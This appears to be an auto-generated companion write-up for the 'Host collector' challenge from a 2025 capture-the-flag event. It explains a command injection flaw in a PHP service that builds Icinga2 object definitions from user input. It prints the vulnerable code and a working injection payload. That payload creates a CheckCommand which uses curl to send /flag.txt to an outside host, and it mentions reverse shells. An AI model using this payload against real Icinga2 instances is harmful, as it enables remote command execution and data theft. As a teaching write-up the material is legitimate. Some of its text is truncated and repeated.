# Host collector

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7D79F68575FCDE11`
> Repository: WuerthPhoenix/wpctf2025
> Original path: challenges/misc/easy/host-collector/walkthrough.md
> Source: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/misc/easy/host-collector/walkthrough.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Wpctf 2025
**Difficulty:** 

## Description

The service consists of a single container that contains both an icinga2 instance and a service (runtime.php). Such service performs two things: exposes an /icinga/create_host endpoint on port 9090 uses Icinga2's API to create a host whenever contacted via the endpoint

## Concept

The PHP service exposes an endpoint at /icinga/create_host which builds an icinga2 command to create a host. Such command is then sent to icinga2 using it's execute command API. When building the command, a command injection vulnerability is being exposed at line 22 of src/runtime.php: The user is supposed to find out that the command is being build using Icinga2's custom language: Icinga2 language reference. From there, the idea is to inject a command which creates a custom CheckCommand object containing the malicious command (e.g. a reverse shell), and a Host which uses such CheckCommand. When created, the Icinga2 instance will periodically check the status of each host using their configu

## Objective

Reproduce the documented solution for Host collector and recover the flag.

## Prerequisites

- The service consists of a single container that contains both an icinga2 instance and a service (runtime.php). Such service performs two things: exposes an /icinga/create_host endpoint on port 9090 uses Icinga2's API to create a host whenever contacted via the endpoint

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability description
- Vulnerability description (command 2)

## Tools

curl, docker

## Phases

### analysis: Vulnerability description

The PHP service exposes an endpoint at /icinga/create_host which builds an icinga2 command to create a host. Such command is then sent to icinga2 using it's execute command API. When building the command, a command injection vulnerability is being exposed at line 22 of src/runtime.php: The user is supposed to find out that the command is being build using Icinga2's custom language: Icinga2 language reference. From there, the idea is to inject a command which creates a custom CheckCommand object

```php
$definition = sprintf('object Host %s { check_command = "hostalive"; address = "%s" }', $objectName, $address);
$command = sprintf("f = function() {\n%s\n}\nInternal.run_with_activation_context(f)", $definition);
```

### analysis: Vulnerability description (command 2)

The PHP service exposes an endpoint at /icinga/create_host which builds an icinga2 command to create a host. Such command is then sent to icinga2 using it's execute command API. When building the command, a command injection vulnerability is being exposed at line 22 of src/runtime.php: The user is supposed to find out that the command is being build using Icinga2's custom language: Icinga2 language reference. From there, the idea is to inject a command which creates a custom CheckCommand object

Documented artifact:
f = function() {
object Host || "pippo" { address = "127.0.0.1", check_command = "hostalive" }
object CheckCommand "reverse" { command = [ "/usr/bin/curl", "--data-binary", "@/flag.txt", "host.docker.internal:42000" ] }
object Host "surprise" { check_command = "reverse", address = "127.0.0.1", check_interval = 1s }
object Host "pippone" || { check_command = "hostalive"; address = "127.0.0.1" }
}
Internal.run_with_activation_context(f)

## Source

- Repository: `WuerthPhoenix/wpctf2025`
- Path: `challenges/misc/easy/host-collector/walkthrough.md`
- Commit: `8dfbc16c6dcc43976fcd225208d5e466def5781a`
- URL: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/misc/easy/host-collector/walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
